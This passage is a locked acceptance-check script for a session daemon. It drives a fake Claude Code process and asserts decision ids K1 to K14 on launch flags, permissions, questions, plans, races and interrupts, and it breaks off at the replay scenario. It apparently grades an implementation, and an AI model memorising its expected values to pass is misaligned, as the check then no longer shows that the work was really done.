// The session runtime's acceptance check (.keryx/runs/mac-foundation/PLAN.md, slice "sessions").
//
// It starts the built daemon (morndo-sessiond, which starts one morndo-keeper per session) in a fresh temporary data
// and run directory, talks to it as a client would — JSON-RPC 2.0, one JSON object per line over the Unix socket, and
// one per text frame over the WebSocket gateway — and drives Claude Code sessions through scripts/fixtures/
// fake-claude.mjs (a scripted stand-in that speaks Claude Code's stream-json control protocol and logs what it
// receives) and terminal sessions through /bin/sh. Every frame is validated against the exported JSON Schema. Each
// assertion carries the plan's decision id (K1..K43; K31..K40 came from the first review and hands-on QA, K41 and
// K42 from the second round's own concerns, K43 from the relay slice). It is locked: implementers do not edit it or the
// fake.
//
// usage: node scripts/sessions-check.ts --bin <dir holding morndo-sessiond and morndo-keeper> [--seed N] [--only K12,K15]
// exit 0 when every case passes

import { spawn, spawnSync, type ChildProcess } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync, chmodSync, mkdirSync } from "node:fs";
import { createRequire } from "node:module";
import net from "node:net";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { isDeepStrictEqual } from "node:util";

const require = createRequire(import.meta.url);
const SCHEMA = "crates/session-api/schema/session.schema.json";
const FAKE = resolve("scripts/fixtures/fake-claude.mjs");
const IDS = Array.from({ length: 56 }, (_, i) => `K${i + 1}`);

const argv = process.argv.slice(2);
const arg = (name: string) => { const i = argv.indexOf(name); return i >= 0 ? argv[i + 1] : undefined; };
const BIN = arg("--bin");
const ONLY = arg("--only")?.split(",") ?? null;
const SEED = Number(arg("--seed") ?? Math.floor(Math.random() * 1e9));
let seedState = SEED;
function rand(min: number, max: number) { seedState = (seedState * 1664525 + 1013904223) % 4294967296; return min + Math.floor((seedState / 4294967296) * (max - min + 1)); }
const pick = <T>(xs: T[]): T => xs[rand(0, xs.length - 1)] as T;

let passed = 0, failed = 0;
const counts: Record<string, number> = {};
function ok(cond: unknown, what: string) {
  const id = /^(K\d+|META)\b/.exec(what)?.[1] ?? "?";
  counts[id] = (counts[id] ?? 0) + 1;
  if (cond) passed++; else { failed++; console.log(`FAIL ${what}`); }
}
function fatal(what: string): never { console.log(`FAIL ${what}`); console.log(`sessions check: ${passed} passed, ${failed + 1} failed`); process.exit(1); }
const short = (v: unknown) => JSON.stringify(v)?.slice(0, 220);
const sleep = (ms: number) => new Promise(r => setTimeout(r, ms));
const same = (a: unknown, b: unknown) => isDeepStrictEqual(a, b);

// ---- the binaries and the schema (K1, K27 first: on the base neither exists)
if (!BIN) fatal("K1 pass --bin <dir> with morndo-sessiond and morndo-keeper");
const SESSIOND = join(BIN, "morndo-sessiond");
const KEEPER = join(BIN, "morndo-keeper");
if (!existsSync(SESSIOND) || !existsSync(KEEPER)) fatal(`K1 no morndo-sessiond and morndo-keeper in ${BIN}`);
if (!existsSync(SCHEMA)) fatal(`K27 no exported schema at ${SCHEMA}`);
const schema: any = JSON.parse(readFileSync(SCHEMA, "utf8"));
const defs: Record<string, any> = schema.$defs ?? {};
for (const name of ["EventEnvelope", "Event", "SessionInfo", "SessionSnapshot", "PendingAction", "Item", "CreateParams", "AnswerParams", "Answer", "SubscribeResult"]) {
  ok(defs[name], `K27 the schema defines ${name}`);
}
ok(typeof schema["x-protocol-version"] === "string" && /^1\.\d+\.\d+$/.test(schema["x-protocol-version"]), `K27 the schema carries x-protocol-version 1.x.y (${schema["x-protocol-version"]})`);
const Ajv2020 = require("ajv/dist/2020.js").default ?? require("ajv/dist/2020.js");
const ajv = new Ajv2020({ strict: true, allErrors: false });
const intFormat = (min: number, max: number) => ({ type: "number", validate: (n: number) => Number.isInteger(n) && n >= min && n <= max });
for (const [f, lo, hi] of [["int64", Number.MIN_SAFE_INTEGER, Number.MAX_SAFE_INTEGER], ["uint64", 0, Number.MAX_SAFE_INTEGER], ["int32", -(2 ** 31), 2 ** 31 - 1], ["uint32", 0, 2 ** 32 - 1], ["uint16", 0, 65535], ["uint8", 0, 255], ["uint", 0, Number.MAX_SAFE_INTEGER]] as const) ajv.addFormat(f, intFormat(lo, hi));
ajv.addFormat("double", { type: "number", validate: (n: number) => Number.isFinite(n) });
ajv.addFormat("float", { type: "number", validate: (n: number) => Number.isFinite(n) });
ajv.addFormat("date-time", { type: "string", validate: (s: string) => !Number.isNaN(Date.parse(s)) && /T/.test(s) });
ajv.addFormat("uuid", { type: "string", validate: (s: string) => /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i.test(s) });
ajv.addKeyword("x-protocol-version");
try { ajv.addSchema(schema, "session"); ajv.getSchema("session#/$defs/Event"); }
catch (e) { fatal(`K27 the schema does not compile in Ajv strict mode: ${String((e as Error).message).slice(0, 300)}`); }
let invalidFrames = 0;
function valid(def: string, value: unknown, what: string) {
  const v = ajv.getSchema(`session#/$defs/${def}`);
  if (!v) { ok(false, `META no definition ${def}`); return false; }
  if (!v(value)) { invalidFrames++; if (invalidFrames <= 8) ok(false, `K27 ${what} is a valid ${def}: ${ajv.errorsText(v.errors).slice(0, 240)} — ${short(value)}`); return false; }
  return true;
}

// ---- a daemon in its own directories
type Ready = { ready: true; socket: string; ws: string | null; pid: number; version: string };
const daemons: Daemon[] = []; // every daemon started, so the final cleanup stops them even when a scenario failed half way
class Daemon {
  proc!: ChildProcess; ready!: Ready; logs = "";
  readonly root: string;
  readonly opts: { ws?: boolean; token?: string; extraArgs?: string[] };
  constructor(root: string, opts: { ws?: boolean; token?: string; extraArgs?: string[] } = {}) { this.root = root; this.opts = opts; }
  get dataDir() { return join(this.root, "data"); }
  get runDir() { return join(this.root, "run"); }
  get fakeLog() { return join(this.root, "fake"); }
  async start(): Promise<Ready> {
    mkdirSync(this.fakeLog, { recursive: true });
    const args = ["--data-dir", this.dataDir, "--run-dir", this.runDir, "--claude-bin", FAKE, "--keeper-bin", KEEPER];
    if (this.opts.ws) {
      const tokenFile = join(this.root, "token");
      writeFileSync(tokenFile, this.opts.token ?? randomBytes(24).toString("hex")); chmodSync(tokenFile, 0o600);
      args.push("--ws", "127.0.0.1:0", "--token-file", tokenFile);
    }
    args.push(...(this.opts.extraArgs ?? []));
    this.proc = spawn(SESSIOND, args, { stdio: ["ignore", "pipe", "pipe"], env: { ...process.env, FAKE_CLAUDE_LOG: this.fakeLog } });
    daemons.push(this);
    this.ready = await new Promise<Ready>((resolveReady, reject) => {
      let out = "";
      const timer = setTimeout(() => reject(new Error(`no ready line in 15 s: ${out.slice(0, 400)} ${this.logs.slice(0, 400)}`)), 15000);
      this.proc.stdout!.on("data", (b: Buffer) => {
        out += b.toString();
        for (const line of out.split("\n")) {
          try { const j = JSON.parse(line); if (j?.ready === true) { clearTimeout(timer); resolveReady(j); return; } } catch { /* not the ready line */ }
        }
      });
      this.proc.stderr!.on("data", (b: Buffer) => { this.logs += b.toString(); if (this.logs.length > 200000) this.logs = this.logs.slice(-100000); });
      this.proc.on("exit", code => { clearTimeout(timer); reject(new Error(`sessiond exited ${code} before ready: ${this.logs.slice(0, 600)}`)); });
    });
    return this.ready;
  }
  /** Stops every session this daemon runs (keepers outlive a killed daemon by design), then the daemon. */
  async teardown() {
    try {
      const c = await Client.unix(this.ready.socket, "teardown");
      await c.request("initialize", { protocolVersion: "1.0", client: { name: "teardown", version: "check" } });
      const running = ((await c.request("session.list")).sessions ?? []).filter((x: any) => x.state !== "exited" && x.state !== "failed");
      for (const x of running) await c.try("session.stop", { sessionId: x.sessionId, force: true });
      const end = Date.now() + 5000;
      while (Date.now() < end) {
        const left = ((await c.request("session.list")).sessions ?? []).filter((x: any) => x.state !== "exited" && x.state !== "failed");
        if (left.length === 0) break;
        await sleep(100);
      }
      c.close();
    } catch { /* the daemon is already gone; the final sweep below stops what is left */ }
    await this.kill("SIGTERM");
  }
  async kill(signal: NodeJS.Signals = "SIGKILL") {
    if (!this.proc || this.proc.exitCode !== null || this.proc.signalCode) return;
    const done = new Promise(r => this.proc.once("exit", r));
    this.proc.kill(signal);
    await Promise.race([done, sleep(5000)]);
  }
}

// ---- a JSON-RPC client over the socket or the gateway
type Notification = { sessionId: string; seq: number; at: string; event: any };
class Client {
  private nextId = 1;
  private waiting = new Map<number, { resolve: (v: any) => void; reject: (e: any) => void }>();
  events: Notification[] = [];
  raw: any[] = [];
  private listeners: Array<() => void> = [];
  closed = false;
  readonly name: string;
  private writeLine: (s: string) => void;
  private closeFn: () => void;
  /** Stop and start reading the socket, so the daemon has to queue what it sends (Unix socket clients only). */
  pause: () => void = () => {};
  resume: () => void = () => {};
  constructor(name: string, writeLine: (s: string) => void, closeFn: () => void) { this.name = name; this.writeLine = writeLine; this.closeFn = closeFn; }
  static unix(path: string, name = "client"): Promise<Client> {
    return new Promise((resolveC, reject) => {
      const sock = net.createConnection(path);
      let buf = "";
      const c = new Client(name, s => sock.write(s + "\n"), () => sock.destroy());
      c.pause = () => sock.pause();
      c.resume = () => sock.resume();
      sock.on("connect", () => resolveC(c));
      sock.on("error", e => { if (!c.closed) reject(e); c.closed = true; });
      sock.on("close", () => { c.closed = true; c.wake(); });
      sock.on("data", (b: Buffer) => {
        buf += b.toString("utf8");
        let i;
        while ((i = buf.indexOf("\n")) >= 0) { const line = buf.slice(0, i); buf = buf.slice(i + 1); if (line.trim()) c.onMessage(line); }
      });
    });
  }
  static ws(url: string, headers: Record<string, string>, name = "ws-client"): Promise<Client> {
    const WebSocket = require("ws");
    return new Promise((resolveC, reject) => {
      const sock = new WebSocket(url, { headers });
      const c = new Client(name, s => sock.send(s), () => sock.close());
      sock.on("open", () => resolveC(c));
      sock.on("unexpected-response", (_req: any, res: any) => reject(Object.assign(new Error(`http ${res.statusCode}`), { status: res.statusCode })));
      sock.on("error", (e: any) => { if (!c.closed) reject(e); });
      sock.on("close", () => { c.closed = true; c.wake(); });
      sock.on("message", (d: Buffer) => c.onMessage(d.toString("utf8")));
    });
  }
  private wake() { const ls = this.listeners; this.listeners = []; ls.forEach(f => f()); }
  onMessage(line: string) {
    let m: any;
    try { m = JSON.parse(line); } catch { ok(false, `K28 ${this.name} got a line that is not JSON: ${line.slice(0, 120)}`); return; }
    this.raw.push(m);
    if (m.id !== undefined && m.method === undefined) {
      const w = this.waiting.get(m.id);
      if (w) { this.waiting.delete(m.id); if (m.error) w.reject(m.error); else w.resolve(m.result); }
    } else if (m.method === "session.event") {
      valid("EventEnvelope", m.params, `${this.name} event`);
      this.events.push(m.params);
    }
    this.wake();
  }
  request(method: string, params: unknown = {}, timeoutMs = 10000): Promise<any> {
    const id = this.nextId++;
    return new Promise((resolveR, reject) => {
      const timer = setTimeout(() => { this.waiting.delete(id); reject({ code: "timeout", message: `${method} got no answer in ${timeoutMs} ms` }); }, timeoutMs);
      this.waiting.set(id, { resolve: v => { clearTimeout(timer); resolveR(v); }, reject: e => { clearTimeout(timer); reject(e); } });
      this.writeLine(JSON.stringify({ jsonrpc: "2.0", id, method, params }));
    });
  }
  send(line: string) { this.writeLine(line); }
  async try(method: string, params: unknown = {}) { try { return { result: await this.request(method, params) }; } catch (e: any) { return { error: e }; } }
  of(sessionId: string) { return this.events.filter(e => e.sessionId === sessionId); }
  async waitFor<T>(pred: () => T | undefined | false | null, timeoutMs = 10000, what = "condition"): Promise<T> {
    const end = Date.now() + timeoutMs;
    for (;;) {
      const v = pred();
      if (v) return v;
      if (this.closed) throw new Error(`${this.name}: the connection closed while waiting for ${what}`);
      if (Date.now() > end) throw new Error(`${this.name}: timed out waiting for ${what}`);
      await new Promise<void>(r => { const t = setTimeout(r, 50); this.listeners.push(() => { clearTimeout(t); r(); }); });
    }
  }
  waitEvent(sessionId: string, pred: (e: any) => boolean, timeoutMs = 10000, what = "event") {
    return this.waitFor(() => this.of(sessionId).find(n => pred(n.event)), timeoutMs, `${what} on ${sessionId.slice(0, 8)}`);
  }
  close() { this.closeFn(); }
}

const scenarios: Array<{ ids: string[]; name: string; fn: () => Promise<void> }> = [];
function scenario(ids: string[], name: string, fn: () => Promise<void>) { scenarios.push({ ids, name, fn }); }
const roots: string[] = [];
function root() { const d = mkdtempSync(join(tmpdir(), "msess-")); roots.push(d); return d; }
async function daemon(opts: ConstructorParameters<typeof Daemon>[1] = {}) { const d = new Daemon(root(), opts); await d.start(); return d; }
async function connect(d: Daemon, name = "client") { const c = await Client.unix(d.ready.socket, name); const init = await c.request("initialize", { protocolVersion: "1.0", client: { name, version: "check" } }); return { c, init }; }
const stdinOf = (d: Daemon, sid: string) => { const f = join(d.fakeLog, `${sid}.stdin.jsonl`); return existsSync(f) ? readFileSync(f, "utf8").split("\n").filter(Boolean).map(l => JSON.parse(l)) : []; };
const runsOf = (d: Daemon, sid: string) => { const f = join(d.fakeLog, `${sid}.runs.jsonl`); return existsSync(f) ? readFileSync(f, "utf8").split("\n").filter(Boolean).map(l => JSON.parse(l)) : []; };
const responsesTo = (d: Daemon, sid: string) => stdinOf(d, sid).filter(m => m.type === "control_response");
async function claudeSession(c: Client, d: Daemon, extra: any = {}) {
  const cwd = join(d.root, `cwd-${randomBytes(3).toString("hex")}`); mkdirSync(cwd);
  const r = await c.request("session.create", { engine: "claude", cwd, title: "fake lane", ...extra });
  valid("SessionInfo", r.session, "session.create result");
  const sid: string = r.session.sessionId;
  const sub = await c.request("session.subscribe", { sessionId: sid });
  valid("SubscribeResult", sub, "session.subscribe result");
  return { sid, cwd, session: r.session };
}
// A session the caller does not watch. A turn of tens of megabytes closes a subscriber that falls 32 MB behind, and on a busy runner that is
// the check's own client.
async function unwatchedSession(c: Client, d: Daemon, title: string) {
  const cwd = join(d.root, `cwd-${randomBytes(3).toString("hex")}`); mkdirSync(cwd);
  const { session } = await c.request("session.create", { engine: "claude", cwd, title });
  valid("SessionInfo", session, "session.create result");
  return { sid: session.sessionId as string, seq: session.lastSeq as number };
}
const say = (c: Client, sid: string, text: string) => c.request("session.send", { sessionId: sid, text });
// The end of an unwatched turn with this many tool results, as session.get tells it; answers the turn's last sequence number. Each tool call
// makes at least two events: without that progress the idle state from before the turn would do.
async function unwatchedTurn(c: Client, sid: string, after: number, results: number, timeoutMs: number): Promise<number> {
  const end = Date.now() + timeoutMs;
  for (;;) {
    const { state, lastSeq } = (await c.request("session.get", { sessionId: sid })).session;
    if (state === "idle" && lastSeq >= after + 2 * results) return lastSeq;
    if (Date.now() >= end) throw new Error(`the ${results}-result turn did not reach idle (state ${state}, seq ${lastSeq}, started at ${after})`);
    await sleep(250);
  }
}
const actionOf = (c: Client, sid: string, kind?: string) => c.waitEvent(sid, e => e.type === "action.requested" && (!kind || e.action?.kind === kind), 10000, `action.requested ${kind ?? ""}`).then(n => n.event.action);
const turnDone = (c: Client, sid: string, after = 0) => c.waitFor(() => c.of(sid).find(n => n.seq > after && n.event.type === "turn.completed"), 15000, "turn.completed");
const lastSeq = (c: Client, sid: string) => c.of(sid).reduce((m, n) => Math.max(m, n.seq), 0);
const textOf = (c: Client, sid: string, fromSeq = 0) => c.of(sid).filter(n => n.seq > fromSeq && n.event.type === "item.delta").map(n => n.event.text).join("");
function seqsMonotonic(c: Client, sid: string) { const s = c.of(sid).map(n => n.seq); return s.every((v, i) => i === 0 || v === s[i - 1]! + 1); }

// ---- K1 K2 K3 K4: start, launch, initialize first, a plain turn
scenario(["K1", "K2", "K3", "K4"], "plain turn", async () => {
  const d = await daemon();
  ok(d.ready.socket === join(d.runDir, "sessiond.sock") && d.ready.pid > 0 && typeof d.ready.version === "string", `K1 the ready line names the socket in the run dir, the pid and a version (${short(d.ready)})`);
  const { c, init } = await connect(d);
  ok(init?.protocolVersion?.startsWith("1.") && Array.isArray(init?.engines) && init.engines.includes("claude") && init.engines.includes("pty"), `K1 initialize answers protocol 1.x and the engines claude and pty (${short(init)})`);
  const empty = await c.request("session.list");
  ok(Array.isArray(empty.sessions) && empty.sessions.length === 0, "K1 a new daemon lists no sessions");
  const { sid, cwd } = await claudeSession(c, d, { claude: { model: "sonnet", permissionMode: "acceptEdits" }, env: { CLAUDE_CONFIG_DIR: "/tmp/example-account" } });
  ok(/^[0-9a-f-]{36}$/.test(sid), `K1 the session id is a UUID (${sid})`);
  await say(c, sid, "SCENARIO hello");
  const done = await turnDone(c, sid);
  const run = runsOf(d, sid)[0];
  const a: string[] = run?.argv ?? [];
  const hasPair = (k: string, v: string) => a.some((x, i) => (x === k && a[i + 1] === v) || x === `${k}=${v}`);
  ok(hasPair("--output-format", "stream-json") && hasPair("--input-format", "stream-json") && a.includes("--verbose"), `K2 claude runs with stream-json in and out and --verbose (${short(a)})`);
  ok(a.includes("--permission-prompt-tool=stdio") || hasPair("--permission-prompt-tool", "stdio"), "K2 permission prompts come to the runtime (--permission-prompt-tool=stdio)");
  ok(a.includes("--include-partial-messages"), "K2 partial messages are streamed");
  ok(hasPair("--session-id", sid) && hasPair("--model", "sonnet") && hasPair("--permission-mode", "acceptEdits"), "K2 the session id, model and permission mode are passed");
  ok(run?.cwd === resolve(cwd) || run?.cwd === cwd || run?.cwd?.endsWith(cwd.slice(-20)), `K2 claude runs in the session's cwd (${run?.cwd})`);
  ok(run?.claudeConfigDir === "/tmp/example-account", "K2 env from session.create reaches the process");
  ok(run && !run.stdinIsTty && !run.stdoutIsTty, "K2 the structured engine uses pipes, not a terminal");
  const first = stdinOf(d, sid)[0];
  ok(first?.type === "control_request" && first?.request?.subtype === "initialize", `K3 the first frame claude receives is initialize (${short(first)})`);
  ok(!existsSync(join(d.fakeLog, `${sid}.order.jsonl`)), "K3 no user message reaches claude before initialize");
  const sent = stdinOf(d, sid).find(m => m.type === "user");
  ok(sent?.message?.role === "user" && (sent.message.content === "SCENARIO hello" || JSON.stringify(sent.message.content).includes("SCENARIO hello")), "K3 session.send becomes a stream-json user message");
  const text = textOf(c, sid);
  ok(text === "Hello from the fake. Ünïcödé ✓ 日本語 🙂", `K4 the deltas add up to the streamed text (${short(text)})`);
  const completed = c.of(sid).filter(n => n.event.type === "item.completed").map(n => n.event.item);
  ok(completed.some(i => i.kind === "assistant" && i.text === text), "K4 the assistant item completes with the full text");
  ok(completed.some(i => i.kind === "user" && /SCENARIO hello/.test(i.text ?? "")), "K4 the user's own message is an item");
  ok(done.event.isError === false && typeof done.event.costUsd === "number" && done.event.costUsd > 0 && done.event.usage?.output_tokens === 42, `K4 turn.completed carries cost and usage (${short(done.event)})`);
  const init2 = c.of(sid).find(n => n.event.type === "claude.init")?.event;
  ok(init2?.model === "claude-haiku-5-5" || init2?.model === "sonnet" || typeof init2?.model === "string", "K4 claude.init reports the model");
  ok(Array.isArray(init2?.capabilities) && init2.capabilities.includes("interrupt_receipt_v1") && init2?.claudeCodeVersion === "2.1.332-fake", `K4 claude.init carries the CLI version and capabilities (${short(init2)})`);
  ok(init2?.subscriptionType === "Claude Max", "K4 claude.init carries the subscription type");
  const states = c.of(sid).filter(n => n.event.type === "state").map(n => n.event.state);
  ok(states.includes("running") && states.at(-1) === "idle", `K4 the state runs and ends idle (${short(states)})`);
  ok(seqsMonotonic(c, sid) && c.of(sid)[0]?.seq === 1, "K4 event seqs start at 1 and have no gap");
  c.close(); await d.teardown();
});

// ---- K5 K6 K7: a permission, allowed, denied, remembered
scenario(["K5", "K6", "K7"], "permissions", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO permission");
  const act = await actionOf(c, sid, "permission");
  valid("PendingAction", act, "permission action");
  ok(act.toolName === "Write" && act.title && act.description === "notes/hello.txt" && act.input?.content === "hi\n" && Array.isArray(act.suggestions) && act.suggestions.length === 1, `K5 a permission names the tool, the target and the suggestions (${short(act)})`);
  const waiting = await c.waitEvent(sid, e => e.type === "state" && e.state === "waiting", 5000, "state waiting");
  ok(waiting, "K5 the session waits while a permission is open");
  const info = (await c.request("session.get", { sessionId: sid })).session;
  ok(info.pendingActions === 1 && info.state === "waiting", `K5 session.get counts the open action (${short(info)})`);
  await c.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "allow" } });
  const res = await c.waitEvent(sid, e => e.type === "action.resolved" && e.actionId === act.actionId, 5000, "resolved");
  ok(res.event.resolution === "allowed", "K5 allowing resolves the action as allowed");
  await turnDone(c, sid);
  const r1 = responsesTo(d, sid)[0];
  ok(r1?.response?.subtype === "success" && r1.response.request_id === act.actionId && r1.response.response?.behavior === "allow" && same(r1.response.response?.updatedInput, act.input) && r1.response.response?.updatedPermissions === undefined, `K5 claude got allow with the original input and no rules (${short(r1)})`);
  ok(c.of(sid).some(n => n.event.type === "item.completed" && n.event.item.kind === "toolResult" && /File created/.test(n.event.item.text ?? "")), "K5 the tool result is an item");
  // deny with a message
  const s2 = await claudeSession(c, d);
  await say(c, s2.sid, "SCENARIO permission");
  const act2 = await actionOf(c, s2.sid, "permission");
  await c.request("session.answer", { sessionId: s2.sid, actionId: act2.actionId, answer: { kind: "deny", message: "Not in that folder. Use drafts/ instead." } });
  await turnDone(c, s2.sid);
  const r2 = responsesTo(d, s2.sid)[0];
  ok(r2?.response?.response?.behavior === "deny" && r2.response.response.message === "Not in that folder. Use drafts/ instead.", "K6 denying sends the person's words to claude");
  ok(c.of(s2.sid).some(n => n.event.type === "action.resolved" && n.event.resolution === "denied"), "K6 the action resolves as denied");
  const done2 = c.of(s2.sid).find(n => n.event.type === "turn.completed")?.event;
  ok(Array.isArray(done2?.denials) && done2.denials.length === 1, "K6 the turn reports the denial");
  // remember
  const s3 = await claudeSession(c, d);
  await say(c, s3.sid, "SCENARIO permission");
  const act3 = await actionOf(c, s3.sid, "permission");
  await c.request("session.answer", { sessionId: s3.sid, actionId: act3.actionId, answer: { kind: "allow", remember: true, updatedInput: { ...act3.input, content: "hi, edited\n" } } });
  await turnDone(c, s3.sid);
  const r3 = responsesTo(d, s3.sid)[0]?.response?.response;
  ok(same(r3?.updatedPermissions, act3.suggestions) && r3?.updatedInput?.content === "hi, edited\n", `K7 remember sends the suggested rules back; an edited input is sent as edited (${short(r3)})`);
  // the hostile fields of a permission: no-default-yes and escape codes in the reason
  const s4 = await claudeSession(c, d);
  await say(c, s4.sid, "SCENARIO bash");
  const act4 = await actionOf(c, s4.sid, "permission");
  ok(act4.defaultToNo === true && act4.suppressAlwaysAllow === true, "K7 default-to-no and no-always-allow are passed on");
  ok(typeof act4.reason === "string" && !act4.reason.includes("\u001b") && act4.reason.includes("Writes a file"), `K7 the reason is shown without escape codes (${short(act4.reason)})`);
  const bad = await c.try("session.answer", { sessionId: s4.sid, actionId: act4.actionId, answer: { kind: "allow", remember: true } });
  ok(bad.error?.code === -32011, `K7 remember is refused where always-allow is suppressed (${short(bad)})`);
  await c.request("session.answer", { sessionId: s4.sid, actionId: act4.actionId, answer: { kind: "deny", message: "no" } });
  c.close(); await d.teardown();
});

// ---- K8 K9: questions and plans
scenario(["K8", "K9"], "questions and plans", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO question");
  const act = await actionOf(c, sid, "question");
  valid("PendingAction", act, "question action");
  ok(Array.isArray(act.questions) && act.questions.length === 2 && act.questions[1].multiSelect === true && act.questions[0].options.length === 2 && act.questions[0].header === "File name", `K8 a question carries its questions, headers, options and multi-select (${short(act.questions)})`);
  const wrong = await c.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "approvePlan" } });
  ok(wrong.error?.code === -32011, "K8 an answer of the wrong kind is refused");
  const missing = await c.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers: { "Which file name should I use?": "beta.txt" } } });
  ok(missing.error?.code === -32602, "K8 every question needs an answer");
  const answers = { "Which file name should I use?": "my-own-name.txt", "Which sections should the file have?": ["Intro", "Links"] };
  await c.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers } });
  await turnDone(c, sid);
  const r = responsesTo(d, sid)[0]?.response?.response;
  ok(r?.behavior === "allow" && same(r?.updatedInput?.questions, act.questions) && same(r?.updatedInput?.answers, answers), `K8 claude gets the questions back with the answers, free text and a list included (${short(r)})`);
  ok(c.of(sid).some(n => n.event.type === "action.resolved" && n.event.resolution === "answered"), "K8 the question resolves as answered");
  // decline a question
  const s1 = await claudeSession(c, d);
  await say(c, s1.sid, "SCENARIO question");
  const q1 = await actionOf(c, s1.sid, "question");
  await c.request("session.answer", { sessionId: s1.sid, actionId: q1.actionId, answer: { kind: "deny", message: "Ask me later." } });
  await turnDone(c, s1.sid);
  ok(responsesTo(d, s1.sid)[0]?.response?.response?.behavior === "deny", "K8 a question can be declined with words");
  // plans
  const s2 = await claudeSession(c, d, { claude: { permissionMode: "plan" } });
  await say(c, s2.sid, "SCENARIO plan");
  const p = await actionOf(c, s2.sid, "plan");
  ok(p.plan?.startsWith("# Plan: create notes.md"), `K9 a plan approval carries the plan text (${short(p)})`);
  await c.request("session.answer", { sessionId: s2.sid, actionId: p.actionId, answer: { kind: "approvePlan" } });
  await turnDone(c, s2.sid);
  const rp = responsesTo(d, s2.sid)[0]?.response?.response;
  ok(rp?.behavior === "allow" && same(rp?.updatedInput, p.input), "K9 approving a plan allows ExitPlanMode with its input");
  ok(c.of(s2.sid).some(n => n.event.type === "action.resolved" && n.event.resolution === "approved"), "K9 the plan resolves as approved");
  const s3 = await claudeSession(c, d, { claude: { permissionMode: "plan" } });
  await say(c, s3.sid, "SCENARIO plan");
  const p3 = await actionOf(c, s3.sid, "plan");
  await c.request("session.answer", { sessionId: s3.sid, actionId: p3.actionId, answer: { kind: "rejectPlan", feedback: "Add a test step first." } });
  await turnDone(c, s3.sid);
  const rr = responsesTo(d, s3.sid)[0]?.response?.response;
  ok(rr?.behavior === "deny" && rr?.message === "Add a test step first.", "K9 rejecting a plan sends the feedback");
  ok(c.of(s3.sid).some(n => n.event.type === "action.resolved" && n.event.resolution === "rejected"), "K9 the plan resolves as rejected");
  c.close(); await d.teardown();
});

// ---- K10 K11: two clients, first answer wins; a withdrawn request
scenario(["K10", "K11"], "races and withdrawals", async () => {
  const d = await daemon();
  const { c: a } = await connect(d, "mac");
  const { c: b } = await connect(d, "web");
  const { sid } = await claudeSession(a, d);
  await b.request("session.subscribe", { sessionId: sid });
  await say(a, sid, "SCENARIO permission");
  const act = await actionOf(a, sid, "permission");
  await actionOf(b, sid, "permission");
  const [ra, rb] = await Promise.all([a.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "allow" } }), b.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "deny", message: "no" } })]);
  const wins = [ra, rb].filter(r => r.result !== undefined).length;
  const loses = [ra, rb].filter(r => r.error?.code === -32010).length;
  ok(wins === 1 && loses === 1, `K10 of two answers to one action, one wins and the other gets -32010 (${short([ra, rb])})`);
  await turnDone(a, sid);
  ok(responsesTo(d, sid).length === 1, "K10 claude receives exactly one answer");
  const resolvedA = (await a.waitEvent(sid, e => e.type === "action.resolved", 5000, "resolved on mac")).event;
  const resolvedB = (await b.waitEvent(sid, e => e.type === "action.resolved", 5000, "resolved on web")).event;
  ok(resolvedA && same(resolvedA, resolvedB) && (resolvedA.by === "mac" || resolvedA.by === "web"), `K10 both clients see the same resolution and who gave it (${short(resolvedA)})`);
  const again = await a.try("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "allow" } });
  ok(again.error?.code === -32010, "K10 answering a resolved action is refused");
  const ghost = await a.try("session.answer", { sessionId: sid, actionId: "00000000-0000-4000-8000-000000000000", answer: { kind: "allow" } });
  ok(ghost.error?.code === -32010, "K10 answering an unknown action is refused");
  // withdrawn
  const s2 = await claudeSession(a, d);
  await say(a, s2.sid, "SCENARIO withdraw");
  const w = await actionOf(a, s2.sid, "permission");
  const res = await a.waitEvent(s2.sid, e => e.type === "action.resolved" && e.actionId === w.actionId, 6000, "withdrawn");
  ok(res.event.resolution === "withdrawn", "K11 a request claude withdraws resolves as withdrawn");
  const late = await a.try("session.answer", { sessionId: s2.sid, actionId: w.actionId, answer: { kind: "allow" } });
  ok(late.error?.code === -32010, "K11 a withdrawn action cannot be answered");
  await turnDone(a, s2.sid);
  ok(responsesTo(d, s2.sid).length === 0, "K11 nothing is sent for a withdrawn request");
  a.close(); b.close(); await d.teardown();
});

// ---- K12 K13: interrupt, and messages while busy
scenario(["K12", "K13"], "interrupt and queue", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO slow");
  await c.waitFor(() => textOf(c, sid).length >= 3, 8000, "slow output");
  const t0 = Date.now();
  const sendWhileBusy = await c.request("session.send", { sessionId: sid, text: "SCENARIO echo queued while busy" });
  ok(Date.now() - t0 < 1000 && sendWhileBusy !== undefined, "K13 a message sent while claude works is accepted at once");
  await c.request("session.interrupt", { sessionId: sid });
  const done = await turnDone(c, sid);
  ok(done.event.isError === true, "K12 an interrupted turn completes as an error");
  const interrupt = stdinOf(d, sid).find(m => m.type === "control_request" && m.request?.subtype === "interrupt");
  ok(interrupt, "K12 interrupt is sent as a control request");
  const echo = await c.waitFor(() => c.of(sid).find(n => n.event.type === "turn.completed" && n.seq > done.seq), 10000, "queued turn");
  ok(textOf(c, sid, done.seq).includes("echo: SCENARIO echo queued while busy"), "K13 the queued message runs after the interrupted turn");
  ok(echo && c.of(sid).filter(n => n.event.type === "state").at(-1)?.event.state === "idle", "K13 the session ends idle");
  const none = await c.try("session.interrupt", { sessionId: sid });
  ok(none.result !== undefined, "K12 interrupting an idle session is harmless");
  c.close(); await d.teardown();
});

// ---- K14: replay and snapshots
scenario(["K14"], "replay", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO hello");
